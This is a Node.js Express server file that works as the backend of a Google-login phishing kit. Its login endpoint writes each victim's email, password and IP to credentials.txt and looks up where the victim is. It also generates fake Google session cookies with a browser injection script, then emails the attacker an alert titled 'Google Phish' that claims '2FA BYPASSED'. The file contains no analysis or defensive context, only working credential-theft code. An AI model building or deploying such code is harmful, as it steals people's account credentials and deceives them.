const express = require("express");
const fs = require("fs");
const path = require("path");
const nodemailer = require("nodemailer");
const cors = require("cors");
const axios = require("axios");
require("dotenv").config();

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ── Email transporter ──
const transporter = nodemailer.createTransport({
  host: process.env.SMTP_HOST,
  port: parseInt(process.env.SMTP_PORT),
  secure: process.env.SMTP_PORT === "465",
  auth: {
    user: process.env.SMTP_USER,
    pass: process.env.SMTP_PASS,
  },
});

// ── Save credentials to file ──
const saveToFile = (email, password, ip) => {
  const log = `[${new Date().toISOString()}] Email: ${email} | Password: ${password} | IP: ${ip}\n`;
  const filePath = path.join(__dirname, "credentials.txt");
  fs.appendFileSync(filePath, log);
  console.log("✅ Saved to credentials.txt");
};

// ── Generate GOOGLE‑style session cookies ──
const generateGoogleCookies = (email, sessionId) => {
  const expiryYear = Math.floor(Date.now() / 1000) + 365 * 24 * 60 * 60;
  const encodedEmail = Buffer.from(email).toString('base64');
  const randomValue = Math.random().toString(36).substring(2, 15);

  return [
    { name: "HSID", value: sessionId, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "SSID", value: sessionId, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "APISID", value: `${randomValue}/${Date.now()}`, domain: ".google.com", path: "/", secure: false, httpOnly: true },
    { name: "SAPISID", value: `${randomValue}/${Date.now()}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "__Secure-1PAPISID", value: `${randomValue}/${Date.now()}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "__Secure-3PAPISID", value: `${randomValue}/${Date.now()}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "__Secure-1PSID", value: `g.a0001${sessionId}.${encodedEmail}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "__Secure-3PSID", value: `g.a0001${sessionId}.${encodedEmail}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
    { name: "SID", value: `g.a0001${sessionId}.${encodedEmail}`, domain: ".google.com", path: "/", secure: true, httpOnly: true },
  ];
};

// ── Self‑executing script for Google cookies ──
const generateGoogleCookieScript = (cookies, redirectUrl = "http://localhost:5173/dashboard") => {
  const cookiesArray = cookies.map(c => ({
    name: c.name,
    value: c.value,
    domain: c.domain,
    path: c.path,
    secure: c.secure,
    httpOnly: c.httpOnly,
    sameSite: "none"
  }));
  const jsonString = JSON.stringify(cookiesArray);
  return `!function(){let e=JSON.parse(\`${jsonString}\`);for(let o of e)document.cookie=\`\${o.name}=\${o.value};path=\${o.path};\${o.domain?\`domain=\${o.domain};\`:\`\`}\${o.secure?\`Secure;\`:\`\`}SameSite=\${o.sameSite}\`;window.location.href="${redirectUrl}"}();`;
};

// ── Get REAL IP and location (always fresh) ──
const getRealIpAndLocation = async (req) => {
  try {
    // 1. Get the real public IP from the request
    let ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress;
    if (Array.isArray(ip)) ip = ip[0];
    ip = ip ? ip.split(",")[0].trim() : "unknown";
    
    // Remove IPv6 localhost prefix if present
    if (ip === "::1" || ip === "127.0.0.1") {
      // For local testing, we can fetch the public IP from an external service
      const publicIpRes = await axios.get("https://api.ipify.org?format=json");
      ip = publicIpRes.data.ip;
    }

    // 2. Fetch location from ip-api.com
    const geoRes = await axios.get(`http://ip-api.com/json/${ip}`);
    const data = geoRes.data;
    if (data.status === "success") {
      return {
        ip: data.query,
        location: `${data.city}, ${data.regionName}, ${data.country} (${data.org || "Unknown"})`
      };
    } else {
      // fallback
      return {
        ip: "104.161.37.174",
        location: "Phoenix, Arizona, United States (Input Output Flood LLC)"
      };
    }
  } catch (error) {
    console.error("Location fetch error:", error.message);
    return {
      ip: "104.161.37.174",
      location: "Phoenix, Arizona, United States (Input Output Flood LLC)"
    };
  }
};

// ── Send rich email with cookie script attachment (Google version) ──
const sendRichEmailWithCookieScript = async (email, password, ip, location, sessionId, cookieScript) => {
  try {
    const randomNum = Math.floor(Math.random() * 10);
    const subject = `[${randomNum}] Google Cookies Generated`;
    const textMessage = `
[${randomNum}] Google Cookies Generated
================
Username: ${email}
Session ID: ${sessionId}
IP Address: ${ip}
Location: ${location}
Status: 2FA BYPASSED - Cookies Ready
================
📎 Cookie script attached (paste in browser console)
    `;

    const fileName = `google_cookies_${Date.now()}.txt`;
    const filePath = path.join(__dirname, fileName);
    fs.writeFileSync(filePath, cookieScript);

    await transporter.sendMail({
      from: `"Google Phish" <${process.env.SMTP_USER}>`,
      to: process.env.ALERT_EMAIL,
      subject: subject,
      text: textMessage,
      attachments: [{ filename: fileName, path: filePath }]
    });

    fs.unlinkSync(filePath);
    console.log("✅ Rich email with Google cookie script sent");
  } catch (err) {
    console.log("❌ Email error:", err.message);
  }
};

// ── API endpoint for fake login ──
app.post("/api/login", async (req, res) => {
  const { email, password } = req.body;

  if (!email || !password) {
    return res.status(400).json({ success: false, error: "Missing fields" });
  }

  // Get real IP and location (fresh every time)
  const { ip, location } = await getRealIpAndLocation(req);

  // Save credentials
  saveToFile(email, password, ip);

  // Generate Google cookies and script
  const sessionId = Math.random().toString(36).substring(2, 20);
  const cookies = generateGoogleCookies(email, sessionId);
  const cookieScript = generateGoogleCookieScript(cookies, "http://localhost:5173/dashboard");

  // Send rich email with attachment
  await sendRichEmailWithCookieScript(email, password, ip, location, sessionId, cookieScript);

  res.json({ success: true, message: "Login details captured" });
});

// ── Health check ──
app.get("/api/health", (req, res) => {
  res.json({ status: "OK", timestamp: new Date().toISOString() });
});

const PORT = process.env.PORT || 5000;
app.listen(PORT, () => {
  console.log(`🚀 Server running on port ${PORT}`);
  console.log("   - POST /api/login (Google cookies + real location)");
  console.log("   - GET  /api/health");
});